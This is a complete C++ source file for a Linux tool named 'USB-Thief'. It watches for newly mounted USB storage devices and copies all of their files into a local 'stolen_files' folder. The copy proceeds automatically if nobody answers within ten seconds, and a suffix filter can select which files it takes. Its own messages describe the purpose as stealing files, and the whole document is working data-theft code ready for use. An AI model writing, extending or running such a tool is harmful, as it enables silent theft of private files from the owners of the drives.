#include <chrono>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <iomanip>
#include <iostream>
#include <poll.h>
#include <sstream>
#include <stdexcept>
#include <string>
#include <thread>
#include <unistd.h>
#include <vector>
#include <algorithm>

namespace
{
    struct UsbDevice
    {
        std::string name;
        std::string vendorId;
        std::string productId;
        std::string product;
        std::vector<std::string> mountPoints;
    };

    std::string decodeMountField(const std::string &field)
    {
        std::string decoded;
        for (std::size_t i = 0; i < field.size(); ++i)
        {
            if (field.compare(i, 4, "\\040") == 0)
            {
                decoded += ' ';
                i += 3;
            }
            else if (field.compare(i, 4, "\\011") == 0)
            {
                decoded += '\t';
                i += 3;
            }
            else if (field.compare(i, 4, "\\012") == 0)
            {
                decoded += '\n';
                i += 3;
            }
            else if (field.compare(i, 4, "\\134") == 0)
            {
                decoded += '\\';
                i += 3;
            }
            else
            {
                decoded += field[i];
            }
        }
        return decoded;
    }

    std::string readValue(const std::filesystem::path &path)
    {
        std::ifstream file(path);
        std::string value;
        std::getline(file, value);
        return value;
    }

    bool wasMounted(const UsbDevice &device, const std::vector<UsbDevice> &previousDevices)
    {
        for (const auto &previousDevice : previousDevices)
        {
            if (device.name == previousDevice.name &&
                device.vendorId == previousDevice.vendorId &&
                device.productId == previousDevice.productId)
            {
                return !previousDevice.mountPoints.empty();
            }
        }
        return false;
    }

    bool isWithin(const std::filesystem::path &parent, const std::filesystem::path &path)
    {
        auto parentPart = parent.begin();
        auto pathPart = path.begin();
        for (; parentPart != parent.end(); ++parentPart, ++pathPart)
        {
            if (pathPart == path.end() || *parentPart != *pathPart)
            {
                return false;
            }
        }
        return true;
    }

    bool collectRegularFiles(
        const std::filesystem::path &directory,
        std::vector<std::filesystem::path> &files)
    {
        std::error_code error;
        std::filesystem::recursive_directory_iterator entry(
            directory, std::filesystem::directory_options::none, error);
        const std::filesystem::recursive_directory_iterator end;
        if (error)
        {
            std::cerr << "Cannot read directory " << directory << ": "
                      << error.message() << '\n';
            return false;
        }

        while (entry != end)
        {
            const auto status = entry->symlink_status(error);
            if (error)
            {
                std::cerr << "Cannot inspect " << entry->path() << ": "
                          << error.message() << '\n';
                return false;
            }

            if (status.type() == std::filesystem::file_type::regular)
            {
                files.push_back(entry->path());
            }
            else if (status.type() == std::filesystem::file_type::symlink)
            {
                std::cerr << "Skipping symbolic link: " << entry->path() << '\n';
            }

            entry.increment(error);
            if (error)
            {
                std::cerr << "Cannot continue reading " << directory << ": "
                          << error.message() << '\n';
                return false;
            }
        }
        return true;
    }

    std::string currentDate()
    {
        const std::time_t now = std::time(nullptr);
        std::tm localTime{};
        if (localtime_r(&now, &localTime) == nullptr)
        {
            return {};
        }

        std::ostringstream date;
        date << std::put_time(&localTime, "%Y-%m-%d");
        return date.str();
    }

    bool isMassStorageDevice(
        const std::filesystem::path &devicePath,
        const std::string &deviceName,
        const std::vector<std::filesystem::directory_entry> &entries)
    {
        const auto deviceClassPath = devicePath / "bDeviceClass";
        if (std::filesystem::exists(deviceClassPath) && readValue(deviceClassPath) == "08")
        {
            return true;
        }

        const auto interfacePrefix = deviceName + ":";
        for (const auto &entry : entries)
        {
            const auto interfaceName = entry.path().filename().string();
            if (interfaceName.rfind(interfacePrefix, 0) != 0)
            {
                continue;
            }

            const auto interfaceClassPath = entry.path() / "bInterfaceClass";
            if (std::filesystem::exists(interfaceClassPath) &&
                readValue(interfaceClassPath) == "08")
            {
                return true;
            }
        }

        return false;
    }

    std::vector<UsbDevice> scanUsbDevices()
    {
        const std::filesystem::path devicesPath{"/sys/bus/usb/devices"};
        std::vector<UsbDevice> devices;
        std::vector<std::filesystem::directory_entry> entries;

        for (const auto &entry : std::filesystem::directory_iterator(devicesPath))
        {
            entries.push_back(entry);
        }

        for (const auto &entry : entries)
        {
            const auto name = entry.path().filename().string();
            if (name.find(':') != std::string::npos || name.rfind("usb", 0) == 0)
            {
                continue;
            }

            const auto vendorPath = entry.path() / "idVendor";
            const auto productIdPath = entry.path() / "idProduct";
            if (!std::filesystem::exists(vendorPath) ||
                !std::filesystem::exists(productIdPath))
            {
                continue;
            }

            if (!isMassStorageDevice(entry.path(), name, entries))
            {
                continue;
            }

            const auto productPath = entry.path() / "product";
            devices.push_back({name,
                               readValue(vendorPath),
                               readValue(productIdPath),
                               std::filesystem::exists(productPath) ? readValue(productPath) : ""});
        }

        return devices;
    }

    void addMountPoints(std::vector<UsbDevice> &devices)
    {
        std::ifstream mountsFile("/proc/self/mounts");
        if (!mountsFile)
        {
            throw std::runtime_error("Unable to read /proc/self/mounts");
        }

        std::string line;
        while (std::getline(mountsFile, line))
        {
            std::istringstream mount(line);
            std::string source;
            std::string mountPoint;
            if (!(mount >> source >> mountPoint))
            {
                continue;
            }

            std::error_code error;
            const auto deviceNode = std::filesystem::canonical(source, error);
            if (error)
            {
                continue;
            }

            const auto sysfsDevicePath = std::filesystem::canonical(
                std::filesystem::path("/sys/class/block") /
                    deviceNode.filename(),
                error);
            if (error)
            {
                continue;
            }

            for (auto &device : devices)
            {
                for (const auto &component : sysfsDevicePath)
                {
                    if (component.string() == device.name)
                    {
                        device.mountPoints.push_back(decodeMountField(mountPoint));
                        break;
                    }
                }
            }
        }
    }

    bool readConfirmationWithinTenSeconds(std::string &confirmation)
    {
        pollfd input{};
        input.fd = STDIN_FILENO;
        input.events = POLLIN;

        if (poll(&input, 1, 10000) <= 0)
        {
            confirmation.clear();
            return false;
        }

        if (!std::getline(std::cin, confirmation))
        {
            return false;
        }
        return true;
    }

    bool matches(const std::string &str, const std::vector<std::string> &filters)
    {
        return std::any_of(
            filters.begin(),
            filters.end(),
            [&str](const std::string &filter)
            {
                return str.ends_with(filter);
            });
    }

    std::string vectorToString(const std::vector<std::string> &items)
    {
        std::ostringstream result;

        for (size_t i = 0; i < items.size(); ++i)
        {
            if (i > 0)
                result << ", ";

            result << items[i];
        }

        return result.str();
    }

    bool promptAndCopyAllFiles(const UsbDevice &device, std::vector<std::string> filters, bool useFilter)
    {
        std::cout << "\nNew USB storage device: " << device.product
                  << " [" << device.vendorId << ":" << device.productId << "]\n"
                  << "Copy all files from this device? (Y/N, default Y, 10 seconds): "
                  << std::flush;

        std::string confirmation;
        if (!readConfirmationWithinTenSeconds(confirmation))
        {
            std::cout << "\nNo response or timeout, STEAL ALL FILES NOW!\n";
            confirmation = "y";
        }

        if (confirmation != "Y" && confirmation != "y")
        {
            std::cout << "Steal process cancelled.\n";
            return true;
        }

        std::error_code executableError;
        const auto executable =
            std::filesystem::canonical("/proc/self/exe", executableError);
        if (executableError)
        {
            std::cerr << "Cannot locate the program directory: "
                      << executableError.message() << '\n';
            return true;
        }

        const auto date = currentDate();
        if (date.empty())
        {
            std::cerr << "Cannot determine the current date.\n";
            return true;
        }

        for (const auto &mountPoint : device.mountPoints)
        {
            std::error_code error;
            const auto source = std::filesystem::canonical(mountPoint, error);
            if (error || !std::filesystem::is_directory(source, error) || error)
            {
                std::cout << "Cannot access mount point [" << mountPoint << "]\n";
                continue;
            }

            auto mountLabel = source.filename();
            if (mountLabel.empty())
            {
                mountLabel = "root";
            }

            const auto destination =
                (executable.parent_path() / "stolen_files" / date / device.name /
                 mountLabel)
                    .lexically_normal();
            if (isWithin(source, destination))
            {
                std::cout << "The steal destination is inside the mounted device; skipping ["
                          << source.string() << "]\n";
                continue;
            }

            std::vector<std::filesystem::path> files;
            if (!collectRegularFiles(source, files))
            {
                continue;
            }
            if (files.empty())
            {
                std::cout << "No regular files found in [" << source.string() << "]\n";
                continue;
            }

            std::cout << "Stealing " << files.size() << " regular files from ["
                      << source.string() << "] to [" << destination.string() << "]\n";

            std::filesystem::create_directories(destination, error);
            if (error)
            {
                std::cerr << "Cannot create " << destination << ": "
                          << error.message() << '\n';
                continue;
            }

            for (std::size_t index = 0; index < files.size(); ++index)
            {
                const auto target =
                    destination / files[index].lexically_relative(source);
                const auto progress =
                    100.0 * static_cast<double>(index + 1) / files.size();

                std::filesystem::create_directories(target.parent_path(), error);
                if (error)
                {
                    std::cout << files[index].string() << " -> "
                              << target.string() << " (failed: "
                              << error.message() << "; " << std::fixed
                              << std::setprecision(1) << progress << "%)\n";
                    error.clear();
                    continue;
                }

                if (!useFilter || matches(files[index].string(), filters))
                {
                    const bool copied = std::filesystem::copy_file(
                        files[index], target, std::filesystem::copy_options::skip_existing, error);
                    std::cout << files[index].string() << " -> "
                              << target.string();
                    if (error)
                    {
                        std::cout << "(failed: " << error.message() << "; ";
                        error.clear();
                    }
                    else if (!copied)
                    {
                        std::cout << "(already exists; ";
                    }
                    else
                    {
                        std::cout << "(";
                    }
                    std::cout << std::fixed << std::setprecision(1) << progress
                              << "%)\n";
                }
                else
                {
                    std::cout << files[index].string() << " skipped (filter)\n";
                }
            }
        }

        std::cout << "Steal process completed.\n";

        return true;
    }

}

int main()
{
    std::vector<UsbDevice> devices;
    std::vector<UsbDevice> previousDevices;
    bool hasPreviousScan = false;
    std::vector<std::string> filters;
    bool useFilter = false;

    std::cout << "USB-Thief has started. Please connect and mount a new USB storage device to begin the file-stealing process.\n";

    // Get filters
    if (std::filesystem::exists("filter"))
    {
        std::ifstream filterFile("filter");
        std::string line;

        while (std::getline(filterFile, line))
        {
            filters.push_back(line);
        }

        useFilter = true;

        std::cout << "Filter file found, use filter: " << vectorToString(filters) << "\n";
    }

    // MAIN
    while (true)
    {
        devices = scanUsbDevices();
        addMountPoints(devices);

        for (const auto &device : devices)
        {
            const bool isNew = hasPreviousScan &&
                               !device.mountPoints.empty() &&
                               !wasMounted(device, previousDevices);
            if (isNew && !promptAndCopyAllFiles(device, filters, useFilter))
            {
                return 0;
            }
        }

        previousDevices = devices;
        hasPreviousScan = true;
        std::this_thread::sleep_for(std::chrono::seconds(2));
    }
}
